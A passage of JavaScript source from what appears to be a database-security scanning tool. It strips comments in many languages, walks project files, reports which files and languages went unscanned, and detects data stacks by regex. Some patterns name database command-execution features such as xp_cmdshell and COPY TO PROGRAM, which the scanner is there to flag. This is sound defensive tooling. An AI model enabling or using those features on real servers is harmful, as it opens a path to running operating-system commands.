          i++;
        } else if (ch === '"') {
          inCsVerbatim = false;
        }
        continue;
      }
      if (inBacktick) {
        out.push(ch);
        if (goRawBacktick) {
          if (ch === '`') inBacktick = false;
        } else if (escaped) {
          escaped = false;
        } else if (ch === '\\') {
          escaped = true;
        } else if (ch === '`') {
          inBacktick = false;
        }
        continue;
      }
      if (quote) {
        out.push(ch);
        if (verbatim) {
          if (ch === '"' && lineText[i + 1] === '"') {
            out.push('"');
            i++;
          } else if (ch === '"') {
            quote = null;
            verbatim = false;
            prevTokenType = 'value';
          }
          continue;
        }
        if (escaped) escaped = false;
        else if (ch === '\\' && !isSql) escaped = true;
        else if (ch === quote) {
          quote = null;
          prevTokenType = 'value';
        }
        continue;
      }
      if (isSql && ch === '$') {
        const tag = readSqlDollarTag(lineText, i);
        if (tag) {
          sqlDollarTag = tag;
          out.push(tag);
          i += tag.length - 1;
          continue;
        }
      }
      if (isSql && ch === "'") {
        inSqlSingleQuote = true;
        const prev = i > 0 ? lineText[i - 1] : '';
        const prev2 = i > 1 ? lineText[i - 2] : '';
        sqlEscapeMode = (prev === 'E' || prev === 'e') && !/[A-Za-z0-9_$]/.test(prev2);
        out.push(ch);
        continue;
      }
      if (ext === '.cs' && ch === '"' && (lineText[i - 1] === '@' || (lineText[i - 1] === '$' && lineText[i - 2] === '@'))) {
        inCsVerbatim = true;
        out.push(ch);
        continue;
      }
      if (ch === '"') {
        quote = ch;
        verbatim = false;
        out.push(ch);
        continue;
      }
      if (ch === '`' && !isSql) {
        if (supportsBacktick) inBacktick = true;
        else quote = ch;
        out.push(ch);
        continue;
      }
      if (ch === "'" && !isSql) {
        const isRustLifetime = ext === '.rs' && lineText[i + 1] !== '\\' && lineText[i + 2] !== "'";
        if (!isRustLifetime) quote = ch;
        out.push(ch);
        continue;
      }
      if (isSql && ch === '-' && lineText[i + 1] === '-') {
        out.push(lineText.slice(i));
        break;
      }
      if (!isSql && ch === '/' && lineText[i + 1] === '/') {
        out.push(lineText.slice(i));
        break;
      }
      if (ext === '.php' && ch === '#' && lineText[i + 1] !== '[') {
        out.push(lineText.slice(i));
        break;
      }
      if (ch === '/' && lineText[i + 1] === '*') {
        blockDepth = 1;
        out.push(' ');
        i++;
        continue;
      }
      if (supportsJsRegex && ch === '/' && prevTokenType === 'op' && !(isMarkupJsx && i > 0 && lineText[i - 1] === '<')) {
        const reEnd = readJsRegexLiteralEnd(lineText, i, regexBudget);
        if (reEnd > i) {
          out.push(lineText.slice(i, reEnd));
          i = reEnd - 1;
          prevTokenType = 'value';
          continue;
        }
      }
      if (supportsJsRegex && /[A-Za-z0-9_$]/.test(ch)) {
        let end = i + 1;
        while (end < lineText.length && /[A-Za-z0-9_$]/.test(lineText[end])) end++;
        const word = lineText.slice(i, end);
        out.push(word);
        prevTokenType = JS_REGEX_PREV_KEYWORDS.has(word) ? 'op' : 'value';
        i = end - 1;
        continue;
      }
      if (supportsJsRegex && !/\s/.test(ch)) {
        prevTokenType = ch === ')' || ch === ']' || ch === '}' ? 'value' : 'op';
      }
      out.push(ch);
    }
    return out.join('');
  });
}

function maskFileComments(rawLines, ext) {
  if (ext === '.xml') return maskXmlComments(rawLines);
  if (ext === '.py') return maskPythonMultilineStrings(rawLines);
  if (C_STYLE_COMMENT_EXTS.has(ext) || ext === '.sql') return maskMultilineBlockComments(rawLines, ext);
  return rawLines;
}

function stripDelimitedComment(text, openToken, closeToken) {
  if (!text.includes(openToken)) return text;
  let out = '';
  let pos = 0;
  while (pos < text.length) {
    const start = text.indexOf(openToken, pos);
    if (start < 0) {
      out += text.slice(pos);
      break;
    }
    out += text.slice(pos, start);
    const end = text.indexOf(closeToken, start + openToken.length);
    if (end < 0) break;
    out += ' ';
    pos = end + closeToken.length;
  }
  return out;
}

const JS_REGEX_PREV_KEYWORDS = new Set([
  'return', 'case', 'throw', 'typeof', 'void', 'delete', 'in', 'instanceof', 'new', 'of', 'yield', 'await', 'else', 'do',
]);

function readJsRegexLiteralEnd(src, startIdx, budgetRef = null) {
  if (startIdx + 1 >= src.length || src[startIdx + 1] === '/' || src[startIdx + 1] === '*') return -1;
  let j = startIdx + 1;
  let inClass = false;
  let escaped = false;
  while (j < src.length) {
    if (budgetRef) {
      if (budgetRef.remaining <= 0) return -1;
      budgetRef.remaining--;
    }
    const c = src[j];
    if (escaped) {
      escaped = false;
    } else if (c === '\\') {
      escaped = true;
    } else if (c === '[' && !inClass) {
      inClass = true;
    } else if (c === ']' && inClass) {
      inClass = false;
    } else if (c === '/' && !inClass) {
      let end = j + 1;
      while (end < src.length && /[a-z]/i.test(src[end])) end++;
      return end;
    }
    j++;
  }
  return -1;
}

function stripInlineComment(lineText, ext, base = '') {
  if (ext === '.bat' || ext === '.cmd') {
    const trimmed = lineText.trim();
    return trimmed.startsWith('::') || /^@?rem(?:\s|$)/i.test(trimmed) ? '' : lineText;
  }
  if (ext === '.xml') {
    return stripDelimitedComment(lineText, '<!--', '-->');
  }
  if (ext === '.sql') {
    if (!lineText.includes('--') && !lineText.includes('/*')) return lineText;
    const out = [];
    let quote = null;
    let escapeMode = false;
    let escaped = false;
    let dollarTag = null;
    let blockDepth = 0;
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (blockDepth > 0) {
        if (ch === '/' && lineText[i + 1] === '*') {
          blockDepth++;
          i++;
          continue;
        }
        if (ch === '*' && lineText[i + 1] === '/') {
          blockDepth--;
          if (blockDepth === 0) out.push(' ');
          i++;
        }
        continue;
      }
      if (dollarTag !== null) {
        if (ch === '$' && lineText.startsWith(dollarTag, i)) {
          out.push(dollarTag);
          i += dollarTag.length - 1;
          dollarTag = null;
          continue;
        }
        out.push(ch);
        continue;
      }
      if (quote) {
        out.push(ch);
        if (escapeMode && escaped) {
          escaped = false;
        } else if (escapeMode && ch === '\\') {
          escaped = true;
        } else if (quote === "'" && ch === "'" && lineText[i + 1] === "'") {
          out.push("'");
          i++;
        } else if (ch === quote) {
          quote = null;
          escapeMode = false;
        }
        continue;
      }
      if (ch === '$') {
        const tag = readSqlDollarTag(lineText, i);
        if (tag) {
          dollarTag = tag;
          out.push(tag);
          i += tag.length - 1;
          continue;
        }
      }
      if (ch === "'" || ch === '"') {
        quote = ch;
        const prev = i > 0 ? lineText[i - 1] : '';
        const prev2 = i > 1 ? lineText[i - 2] : '';
        escapeMode = ch === "'" && (prev === 'E' || prev === 'e') && !/[A-Za-z0-9_$]/.test(prev2);
        out.push(ch);
        continue;
      }
      if (ch === '-' && lineText[i + 1] === '-') break;
      if (ch === '/' && lineText[i + 1] === '*') {
        blockDepth = 1;
        i++;
        continue;
      }
      out.push(ch);
    }
    return out.join('');
  }

  if (HASH_COMMENT_EXTS.has(ext) || isEnvFile(base)) {
    // Redis/Valkey ACL user rules use `#<sha256>` password hashes; only full-line `#` is a comment there
    if (ext === '.acl' || (REDIS_CONF_RE.test(base) && /^\s*user\s+/i.test(lineText))) {
      return lineText.trimStart().startsWith('#') ? '' : lineText;
    }
    const supportsIniSemi = ext === '.cnf' || ext === '.ini';
    if (!lineText.includes('#') && !(supportsIniSemi && lineText.includes(';'))) return lineText;
    const isYaml = YAML_EXTS.has(ext) || MONGO_CONF_RE.test(base);
    const isRawSingleQuote = isYaml || ext === '.sh' || ext === '.bash' || ext === '.ps1';
    let quote = null;
    let escaped = false;
    for (let i = 0; i < lineText.length; i++) {
      const ch = lineText[i];
      if (quote) {
        if (isRawSingleQuote && quote === "'") {
          if (ch === "'") {
            if (isYaml && lineText[i + 1] === "'") {
              i++;
              continue;
            }
            quote = null;
          }
          continue;
        }
        if (escaped) escaped = false;
        else if (ch === '\\') escaped = true;
        else if (ch === quote) quote = null;
        continue;
      }
      if (ch === "'" || ch === '"') {
        if (isYaml && i > 0 && !/[\s:\[,{=-]/.test(lineText[i - 1])) {
          continue;
        }
        quote = ch;
        continue;
      }
      if (ch === '#' && (i === 0 || /\s/.test(lineText[i - 1]))) return lineText.slice(0, i);
      if (supportsIniSemi && ch === ';' && (i === 0 || /\s/.test(lineText[i - 1]))) return lineText.slice(0, i);
    }
    return lineText;
  }

  if (!C_STYLE_COMMENT_EXTS.has(ext)) return lineText;
  const isPhp = ext === '.php';
  const goRawBacktick = ext === '.go';
  if (!lineText.includes('//') && !lineText.includes('/*') && !(isPhp && lineText.includes('#'))) return lineText;

  const out = [];
  let quote = null;
  let verbatim = false;
  let escaped = false;
  const supportsJsRegex =
    ext === '.ts' || ext === '.tsx' || ext === '.js' || ext === '.jsx' || ext === '.mjs' || ext === '.cjs' || ext === '.mts' || ext === '.cts';
  const isMarkupJsx = ext === '.jsx' || ext === '.tsx' || ext === '.vue' || ext === '.svelte' || ext === '.astro';
  let prevTokenType = 'op';
  const regexBudget = { remaining: lineText.length };
  for (let i = 0; i < lineText.length; i++) {
    const ch = lineText[i];
    if (quote) {
      out.push(ch);
      if (verbatim) {
        if (ch === '"' && lineText[i + 1] === '"') {
          out.push('"');
          i++;
        } else if (ch === '"') {
          quote = null;
          verbatim = false;
          prevTokenType = 'value';
        }
        continue;
      }
      if (goRawBacktick && quote === '`') {
        if (ch === '`') {
          quote = null;
          prevTokenType = 'value';
        }
        continue;
      }
      if (escaped) escaped = false;
      else if (ch === '\\') escaped = true;
      else if (ch === quote) {
        quote = null;
        prevTokenType = 'value';
      }
      continue;
    }
    if (ch === '"') {
      quote = ch;
      verbatim =
        ext === '.cs' && (lineText[i - 1] === '@' || (lineText[i - 1] === '$' && lineText[i - 2] === '@'));
      out.push(ch);
      continue;
    }
    if (ch === '`') {
      quote = ch;
      out.push(ch);
      continue;
    }
    if (ch === "'") {
      const isRustLifetime = ext === '.rs' && lineText[i + 1] !== '\\' && lineText[i + 2] !== "'";
      if (!isRustLifetime) quote = ch;
      out.push(ch);
      continue;
    }
    if (ch === '/' && lineText[i + 1] === '/') {
      if (isMarkupJsx && /[A-Za-z][A-Za-z0-9+.-]*:$/.test(lineText.slice(Math.max(0, i - 16), i))) {
        out.push('//');
        i++;
        continue;
      }
      break;
    }
    if (isPhp && ch === '#' && lineText[i + 1] !== '[') break;
    if (ch === '/' && lineText[i + 1] === '*') {
      const end = lineText.indexOf('*/', i + 2);
      if (end < 0) break;
      out.push(' ');
      i = end + 1;
      continue;
    }
    if (supportsJsRegex && ch === '/' && prevTokenType === 'op' && !(isMarkupJsx && i > 0 && lineText[i - 1] === '<')) {
      const reEnd = readJsRegexLiteralEnd(lineText, i, regexBudget);
      if (reEnd > i) {
        out.push(lineText.slice(i, reEnd));
        i = reEnd - 1;
        prevTokenType = 'value';
        continue;
      }
    }
    if (supportsJsRegex && /[A-Za-z0-9_$]/.test(ch)) {
      let end = i + 1;
      while (end < lineText.length && /[A-Za-z0-9_$]/.test(lineText[end])) end++;
      const word = lineText.slice(i, end);
      out.push(word);
      prevTokenType = JS_REGEX_PREV_KEYWORDS.has(word) ? 'op' : 'value';
      i = end - 1;
      continue;
    }
    if (supportsJsRegex && !/\s/.test(ch)) {
      prevTokenType = ch === ')' || ch === ']' || ch === '}' ? 'value' : 'op';
    }
    out.push(ch);
  }
  return out.join('');
}

function isCommentLine(lineText, ext, base = '') {
  const trimmed = lineText.trim();
  if (!trimmed) return true;
  if (ext === '.bat' || ext === '.cmd') return trimmed.startsWith('::') || /^@?rem(?:\s|$)/i.test(trimmed);
  if (ext === '.xml') {
    return trimmed.startsWith('<!--') && !stripInlineComment(trimmed, ext, base).trim();
  }
  if (ext === '.sql') {
    if (trimmed.startsWith('--')) return true;
    if (trimmed.startsWith('/*')) return !stripInlineComment(trimmed, ext, base).trim();
    return false;
  }
  if (HASH_COMMENT_EXTS.has(ext) || isEnvFile(base)) {
    if (trimmed.startsWith('#')) return true;
    if ((ext === '.cnf' || ext === '.ini' || ext === '.properties') && trimmed.startsWith(';')) return true;
    if (ext === '.properties' && trimmed.startsWith('!')) return true;
    return false;
  }
  if (ext === '.php' && trimmed.startsWith('#') && !trimmed.startsWith('#[')) return true;
  if (trimmed.startsWith('//')) return true;
  if (trimmed.startsWith('/*')) return !stripInlineComment(trimmed, ext, base).trim();
  return false;
}

function isTestOrFixturePath(posixRel, base) {
  return TEST_DIR_RE.test(posixRel) || TEST_FILE_RE.test(base);
}

function isNonProdStackPath(posixRel, base) {
  return isTestOrFixturePath(posixRel, base) || EXAMPLE_DIR_RE.test(posixRel);
}

function isRedFlagCandidateFile(ext, base) {
  return CODE_EXTS.has(ext) || isEnvFile(base);
}

function toPosixPath(p) {
  return p.split(path.sep).join('/');
}

function sanitizeOutputPath(p) {
  return String(p ?? '')
    .replace(/\x1b\[[0-9;?]*[ -/]*[@-~]/g, '')
    .replace(/\x1b\][^\x07\x1b]*(?:\x07|\x1b\\)/g, '')
    .replace(/[\x00-\x1f\x7f-\x9f\u00ad\u2028\u2029\p{Default_Ignorable_Code_Point}]/gu, '');
}

function isNonEmptyString(value) {
  return typeof value === 'string' && value.trim().length > 0;
}

const QUIET_IGNORE_DIRS = new Set(['.git', 'node_modules', '__pycache__', '.venv', 'venv', 'coverage']);
const MAX_COVERAGE_LIST = 50;
const COVERAGE_NOTE =
  'Empty entry_points/red_flags never prove absence of risk: directories, oversize files, truncated walks/lines, and languages listed here were NOT inspected by this guard. Review them manually or with another tool before reporting a clean result. A language listed here may be covered by another sevia guard (see --platform).';
const UNSCANNED_LANGUAGE_EXTS = {
  '.rb': 'Ruby',
  '.erb': 'Ruby (ERB)',
  '.cs': 'C#',
  '.cshtml': 'C# (Razor)',
  '.vb': 'Visual Basic',
  '.kt': 'Kotlin',
  '.kts': 'Kotlin',
  '.scala': 'Scala',
  '.groovy': 'Groovy',
  '.ex': 'Elixir',
  '.exs': 'Elixir',
  '.tf': 'Terraform',
  '.tfvars': 'Terraform',
  '.swift': 'Swift',
  '.dart': 'Dart',
  '.java': 'Java',
  '.go': 'Go',
  '.php': 'PHP',
  '.py': 'Python',
  '.rs': 'Rust',
  '.ts': 'TypeScript',
  '.tsx': 'TypeScript',
  '.mts': 'TypeScript',
  '.cts': 'TypeScript',
  '.js': 'JavaScript',
  '.jsx': 'JavaScript',
  '.mjs': 'JavaScript',
  '.cjs': 'JavaScript',
  '.vue': 'Vue',
  '.svelte': 'Svelte',
  '.astro': 'Astro',
  '.sh': 'Shell',
  '.bash': 'Shell',
  '.ps1': 'PowerShell',
  '.bat': 'Batch',
  '.cmd': 'Batch',
  '.c': 'C',
  '.cpp': 'C++',
};

function createCoverageTracker() {
  return { skippedDirs: [], skippedDirsTotal: 0, skippedFiles: [], skippedFilesTotal: 0, scannedFiles: 0 };
}

function recordSkippedDir(tracker, relPath, reason) {
  if (!tracker) return;
  tracker.skippedDirsTotal++;
  if (tracker.skippedDirs.length < MAX_COVERAGE_LIST) {
    tracker.skippedDirs.push({ path: sanitizeOutputPath(relPath), reason });
  }
}

function recordSkippedFile(tracker, relPath, reason) {
  if (!tracker) return;
  tracker.skippedFilesTotal++;
  if (tracker.skippedFiles.length < MAX_COVERAGE_LIST) {
    tracker.skippedFiles.push({ file: sanitizeOutputPath(relPath), reason });
  }
}

function classifyUnreadable(filePath) {
  try {
    return fs.statSync(filePath).size > MAX_FILE_BYTES ? 'oversize' : 'unreadable';
  } catch {
    return 'unreadable';
  }
}

function buildCoverageReport(
  tracker,
  allFiles,
  { filesTruncated = false, skippedOverlongLines = 0, rootDir = null, excludedStackSignals = [] } = {}
) {
  const languages = new Map();
  for (const file of allFiles) {
    const ext = path.extname(file).toLowerCase();
    const language = UNSCANNED_LANGUAGE_EXTS[ext];
    if (!language || CODE_EXTS.has(ext)) continue;
    const entry = languages.get(language) || { language, extensions: new Set(), files: 0, directories: new Set() };
    entry.extensions.add(ext);
    entry.files++;
    if (rootDir) {
      const dirRel = toPosixPath(path.dirname(path.relative(rootDir, file)));
      entry.directories.add(sanitizeOutputPath(dirRel || '.'));
    }
    languages.set(language, entry);
  }
  const unscannedLanguages = [...languages.values()]
    .map((e) => ({
      language: e.language,
      extensions: [...e.extensions].sort(),
      files: e.files,
      directories: [...e.directories].sort().slice(0, 10),
    }))
    .sort((a, b) => b.files - a.files || a.language.localeCompare(b.language));
  return {
    complete:
      tracker.skippedDirsTotal === 0 &&
      tracker.skippedFilesTotal === 0 &&
      unscannedLanguages.length === 0 &&
      !filesTruncated &&
      skippedOverlongLines === 0,
    files_walked: allFiles.length,
    files_pattern_scanned: tracker.scannedFiles,
    files_truncated: Boolean(filesTruncated),
    skipped_overlong_lines: skippedOverlongLines,
    skipped_dirs_total: tracker.skippedDirsTotal,
    skipped_dirs: tracker.skippedDirs,
    skipped_files_total: tracker.skippedFilesTotal,
    skipped_files: tracker.skippedFiles,
    unscanned_languages: unscannedLanguages,
    excluded_stack_signals: excludedStackSignals,
    note: COVERAGE_NOTE,
  };
}

function walkFiles(rootDir, maxFiles = DEFAULT_MAX_FILES, tracker = null) {
  const files = [];
  let truncated = false;
  const unlimited = maxFiles === 0;
  function walk(dir) {
    if (truncated) return;
    let entries;
    try {
      entries = fs.readdirSync(dir, { withFileTypes: true });
    } catch {
      const relPosix = dir === rootDir ? '.' : toPosixPath(path.relative(rootDir, dir));
      recordSkippedDir(tracker, relPosix, 'unreadable');
      return;
    }
    const isProjectRoot = dir === rootDir || entries.some((e) => isProjectManifestEntry(e));
    for (const entry of entries) {
      if (truncated) return;
      const fullPath = path.join(dir, entry.name);
      if (entry.isDirectory()) {
        const relPosix = toPosixPath(path.relative(rootDir, fullPath));
        if (IGNORE_DIRS.has(entry.name)) {
          if (!QUIET_IGNORE_DIRS.has(entry.name)) {
            recordSkippedDir(tracker, relPosix, 'ignored_dir');
          }
          continue;
        }
        if (isProjectRoot && BUILD_OUTPUT_DIRS.has(entry.name)) {
          recordSkippedDir(tracker, relPosix, 'ignored_dir');
          continue;
        }
        if (INSTALLED_SKILLS_DIR_RE.test(relPosix)) {
          recordSkippedDir(tracker, relPosix, 'installed_skills_dir');
          continue;
        }
        walk(fullPath);
      } else if (entry.isSymbolicLink()) {
        const relPosix = toPosixPath(path.relative(rootDir, fullPath));
        recordSkippedFile(tracker, relPosix, 'symlink');
      } else if (entry.isFile()) {
        if (!unlimited && files.length >= maxFiles) {
          truncated = true;
          return;
        }
        files.push(fullPath);
      }
    }
  }
  walk(rootDir);
  return { files, truncated };
}

function safeReadText(filePath) {
  try {
    const stat = fs.statSync(filePath);
    if (stat.size > MAX_FILE_BYTES) return null;
    return fs.readFileSync(filePath, 'utf8').replace(/^\uFEFF/, '');
  } catch {
    return null;
  }
}

function getCachedText(filePath, fileCache) {
  if (fileCache.has(filePath)) return fileCache.get(filePath);
  const raw = safeReadText(filePath);
  if (raw !== null) fileCache.set(filePath, raw);
  return raw;
}

function detectStacks(files, fileCache, resolvedRoot) {
  const stacks = new Set();
  for (const full of files) {
    const base = path.basename(full);
    const ext = path.extname(full).toLowerCase();
    const rel = toPosixPath(path.relative(resolvedRoot, full));
    if (PG_HBA_FILE_RE.test(base) || PG_CONF_FILE_RE.test(base) || PG_SERVICE_CONF_RE.test(base)) stacks.add('postgresql');
    if (PGBOUNCER_CONF_RE.test(base)) {
      stacks.add('postgresql');
      stacks.add('migrations_orm');
    }
    if (MYSQL_CONF_RE.test(base)) stacks.add('mysql');
    if (REDIS_CONF_RE.test(base) || ext === '.acl') stacks.add('redis');
    if (RABBITMQ_CONF_RE.test(base)) stacks.add('warehouses_streaming');
    if (MONGO_CONF_RE.test(base)) stacks.add('mongodb');
    if (SEARCH_CONF_RE.test(base)) stacks.add('search_vector');
    if (
      base === 'schema.prisma' ||
      PRISMA_CONF_RE.test(base) ||
      DRIZZLE_CONF_RE.test(base) ||
      ORM_CONFIG_FILE_RE.test(base) ||
      base === 'alembic.ini' ||
      base === 'flyway.conf' ||
      base === 'liquibase.properties' ||
      MIGRATION_DIR_RE.test(rel)
    ) {
      stacks.add(base.toLowerCase() === 'airflow.cfg' ? 'warehouses_streaming' : 'migrations_orm');
    }
    if (base === 'dbt_project.yml' || base === 'dbt_project.yaml') {
      stacks.add('warehouses_streaming');
    }
    if (!isRedFlagCandidateFile(ext, base)) continue;
    const raw = getCachedText(full, fileCache);
    if (!raw) continue;
    if (
      /\b(?:ROW\s+LEVEL\s+SECURITY|SECURITY\s+DEFINER|pg_catalog|pgaudit|set_config|pgp_sym_(?:encrypt|decrypt)(?:_bytea)?|pgvector|psycopg|PGSSLMODE|server_tls_sslmode|pgx|pgjdbc|npgsql|asyncpg|BYPASSRLS|pg_execute_server_program)\b|\bCOPY\b[^\n;]*\b(?:TO|FROM)\s+PROGRAM\b|\bGRANT\s+(?:CREATE\s+ON\s+SCHEMA\s+["']?public["']?|ALL(?:\s+PRIVILEGES)?\s+ON\s+TABLE\b[^\n;]*\bTO\s+PUBLIC)\b|postgres(?:ql)?:\/\//i.test(
        raw
      )
    ) {
      stacks.add('postgresql');
    }
    if (
      /\b(?:local[_-]infile|secure[_-]file[_-]priv|allowLoadLocalInfile|mysql2?|mariadb|xp_cmdshell|sp_configure|TrustServerCertificate|pymysql|mssql|tedious)\b|(?:mysql|jdbc:(?:mysql|mariadb|sqlserver)):\/\//i.test(
        raw
      )
    ) {
      stacks.add('mysql');
    }
    if (
      /\b(?:protected-mode|tls-replication|tls-cluster|ioredis|go-redis|valkey|celery|CELERY_ACCEPT_CONTENT|CELERY_TASK_SERIALIZER)\b|rediss?:\/\/|valkeys?:\/\//i.test(
        raw
      )
    ) {
      stacks.add('redis');
    }
    if (
      /\b(?:javascriptEnabled|autoEncryption|keyVaultNamespace|pymongo|mongoose|MongoClient|tlsAllowInvalidCertificates|tlsInsecure|sslValidate)\b|mongodb(?:\+srv)?:\/\//i.test(
        raw
      )
    ) {
      stacks.add('mongodb');
    }
    if (
      /\b(?:xpack\.security|plugins\.security|DISABLE_SECURITY_PLUGIN|QdrantClient|@qdrant\/|qdrant|Pinecone|weaviate|milvus|pymilvus|chromadb|lancedb|@elastic\/elasticsearch|@opensearch-project\/)\b/i.test(
        raw
      )
    ) {
      stacks.add('search_vector');
    }
    if (
      /\b(?:prisma|PrismaClient|drizzle-orm|typeorm|DataSource|sequelize|Sequelize|knex|sqlalchemy|SQLALCHEMY_ECHO|create_(?:async_)?engine|hibernate|spring\.jpa|alembic|flyway|liquibase|pool_mode\s*=)\b/i.test(
        raw
      )
    ) {
      stacks.add('migrations_orm');
    }
    if (
      /\b(?:snowflake|bigquery|databricks|unity_catalog|redshift|pyiceberg|iceberg|delta[_-]lake|delta-spark|kafkajs|confluent[_-]kafka|kafka-python|sarama|rdkafka|kafka-go|spring\.kafka|redpanda|allow\.everyone\.if\.no\.acl\.found|KAFKA_(?:CFG_)?ALLOW_EVERYONE_IF_NO_ACL_FOUND|KAFKA_(?:CFG_)?(?:ADVERTISED_)?LISTENERS|schema[_-]registry|amqplib|rabbitmq|loopback_users|jetstream|clickhouse|dynamodb|LeadingKeys|MASKING\s+POLICY|ROW\s+ACCESS\s+POLICY|expire_snapshots|google-cloud-dlp|presidio|airflow|pyspark)\b|<(?:clickhouse|yandex)>|amqps?:\/\//i.test(
        raw
      )
    ) {
      stacks.add('warehouses_streaming');
    }
    if (
      /\b(?:consent_ledger|retention_expires_at|expireAfterSeconds|DataDeletionRequested|subject_encryption_keys|erasure_receipts|UU\s*PDP|GDPR|right_to_erasure|crypto[_-]shred|handleErasureRequest|eraseAccount\w*|erase_user|deleteUserData|purgePii|forgetUser|deleted_at)\b/i.test(
        raw
      )
    ) {
      stacks.add('privacy_pii');
    }
  }
  return [...stacks].sort();
}

function collectExcludedStackSignals(nonProdFiles, detectedStacks, fileCache, resolvedRoot) {
  if (!nonProdFiles || nonProdFiles.length === 0) return [];
  const excludedSet = new Set(detectStacks(nonProdFiles, fileCache, resolvedRoot).filter((s) => !detectedStacks.includes(s)));
  if (excludedSet.size === 0) return [];
  const byDir = new Map();
  for (const f of nonProdFiles) {
    const dirRel = sanitizeOutputPath(toPosixPath(path.dirname(path.relative(resolvedRoot, f))) || '.');
    if (!byDir.has(dirRel)) byDir.set(dirRel, []);
    byDir.get(dirRel).push(f);
  }
  const stackDirs = new Map([...excludedSet].map((s) => [s, new Set()]));
  for (const [dirRel, dirFiles] of byDir.entries()) {
    const found = detectStacks(dirFiles, fileCache, resolvedRoot);
    for (const s of found) {
      if (excludedSet.has(s)) stackDirs.get(s).add(dirRel);
    }
  }
  const fallbackDirs = [...byDir.keys()].sort().slice(0, 10);
  return [...excludedSet].sort().map((stack) => {
    const dirs = [...stackDirs.get(stack)].sort().slice(0, 10);
    return { stack, directories: dirs.length > 0 ? dirs : fallbackDirs };
  });
}

function isDataManifest(base, posixRel) {
  if (
    PG_HBA_FILE_RE.test(base) ||
    PG_CONF_FILE_RE.test(base) ||
    PG_SERVICE_CONF_RE.test(base) ||
    PGBOUNCER_CONF_RE.test(base) ||
    MYSQL_CONF_RE.test(base) ||
    REDIS_CONF_RE.test(base) ||
    RABBITMQ_CONF_RE.test(base) ||
    MONGO_CONF_RE.test(base) ||
    SEARCH_CONF_RE.test(base) ||
    DRIZZLE_CONF_RE.test(base) ||
    PRISMA_CONF_RE.test(base) ||
    ORM_CONFIG_FILE_RE.test(base) ||
    base === 'schema.prisma' ||
    base === 'alembic.ini' ||
    base === 'flyway.conf' ||
    base === 'liquibase.properties' ||
    base === 'dbt_project.yml' ||
    base === 'dbt_project.yaml' ||
    base.endsWith('.acl') ||
    base.endsWith('.sql') ||
    MIGRATION_DIR_RE.test(posixRel)
  ) {
    return true;
  }
  return false;
}

const HIGH_PRIORITY_ENTRY_CATEGORIES = new Set([
  'data_manifest_or_config',
  'committed_credential_file',
  'sql_schema_auth_rls',
  'nosql_cache_search_config',
  'db_tls_crypto_backup',
]);

function selectPrioritizedEntries(entryPoints, maxEntries) {
  const buckets = [new Map(), new Map()];
  for (const ep of entryPoints) {
    const priority = ep.categories.some((c) => HIGH_PRIORITY_ENTRY_CATEGORIES.has(c)) ? 0 : 1;
    const bucket = buckets[priority];
    if (!bucket.has(ep.file)) bucket.set(ep.file, []);
    bucket.get(ep.file).push(ep);
  }
  const selected = [];
  for (const byFile of buckets) {
    if (selected.length >= maxEntries) break;
    const queues = [...byFile.values()];
    let cursor = 0;
    let progressed = true;
    while (selected.length < maxEntries && progressed) {
      progressed = false;
      for (const q of queues) {
        if (cursor < q.length) {
          selected.push(q[cursor]);
          progressed = true;
          if (selected.length >= maxEntries) break;
        }
      }
      cursor++;
    }
  }
  return selected;
}

function compactEntryPoints(entryPoints, maxEntries) {
  const byFile = new Map();
  for (const ep of entryPoints) {
    const p = ep.categories.some((c) => HIGH_PRIORITY_ENTRY_CATEGORIES.has(c)) ? 0 : 1;
    let rec = byFile.get(ep.file);
    if (!rec) {
      rec = { file: ep.file, categories: new Set(), lines: new Set(), priority: p, order: byFile.size, epCount: 0 };
      byFile.set(ep.file, rec);
    } else if (p < rec.priority) {
      rec.priority = p;
    }
    for (const c of ep.categories) rec.categories.add(c);
    if (Number.isInteger(ep.line)) rec.lines.add(ep.line);
    rec.epCount++;
  }
  const grouped = [...byFile.values()].sort((a, b) => a.priority - b.priority || a.order - b.order);
  const truncated = maxEntries > 0 && grouped.length > maxEntries;
  const selected = truncated ? grouped.slice(0, maxEntries) : grouped;
  return {
    groupedTotal: grouped.length,
    returned: selected.map((r) => ({
      file: r.file,
      categories: [...r.categories].sort(),
      lines: [...r.lines].sort((a, b) => a - b),
    })),
    returnedEntryCount: selected.reduce((sum, r) => sum + r.epCount, 0),
    truncated,
  };
}

const HIGH_PRIORITY_RED_FLAG_RULES = new Set(['DAT-01', 'DAT-03', 'DAT-05', 'DAT-09']);
const HIGH_PRIORITY_RED_FLAG_IDS = new Set([
  'celery_pickle_serializer',
  'mongo_auth_disabled',
  'elasticsearch_security_disabled',
  'kafka_allow_everyone_no_acl_or_plaintext_all',
]);
const LOW_PRIORITY_RED_FLAG_IDS = new Set(['orm_prod_query_logging', 'console_log_sensitive_field']);

function getRedFlagPriority(rf) {
  if (LOW_PRIORITY_RED_FLAG_IDS.has(rf.id)) return 2;
  if (HIGH_PRIORITY_RED_FLAG_RULES.has(rf.rule) || HIGH_PRIORITY_RED_FLAG_IDS.has(rf.id)) return 0;
  return 1;
}

function selectPrioritizedRedFlags(redFlags, maxRedFlags) {
  const tiers = [new Map(), new Map(), new Map()];
  for (const rf of redFlags) {
    const tierIdx = getRedFlagPriority(rf);
    const key = `${rf.rule || ''}/${rf.id || ''}`;
    const bucket = tiers[tierIdx];
    if (!bucket.has(key)) bucket.set(key, []);
    bucket.get(key).push(rf);
  }
  const tierQueues = tiers.map((bucket) =>
    [...bucket.entries()]
      .sort((a, b) => (a[0] < b[0] ? -1 : a[0] > b[0] ? 1 : 0))
      .map(([, items]) => items)
  );
  const selected = [];
  const cursors = tierQueues.map((qs) => qs.map(() => 0));
  for (let t = 0; t <= 1 && selected.length < maxRedFlags; t++) {
    for (let qi = 0; qi < tierQueues[t].length && selected.length < maxRedFlags; qi++) {
      const q = tierQueues[t][qi];
      if (cursors[t][qi] < q.length) {
        selected.push(q[cursors[t][qi]++]);
      }
    }
  }
  for (let t = 0; t < tierQueues.length && selected.length < maxRedFlags; t++) {
    const qs = tierQueues[t];
    let progressed = true;
    while (selected.length < maxRedFlags && progressed) {
      progressed = false;
      for (let qi = 0; qi < qs.length; qi++) {
        if (cursors[t][qi] < qs[qi].length) {
          selected.push(qs[qi][cursors[t][qi]++]);
          progressed = true;
          if (selected.length >= maxRedFlags) break;
        }
      }
    }
  }
  return selected;
}

function computeRecommendedResources(stacks) {
  const rec = [];
  const add = (p) => {
    if (!rec.includes(p)) rec.push(p);
  };
  if (stacks.includes('postgresql') || stacks.includes('mysql')) {
    add('resources/01-postgresql-mysql-hardening.md');
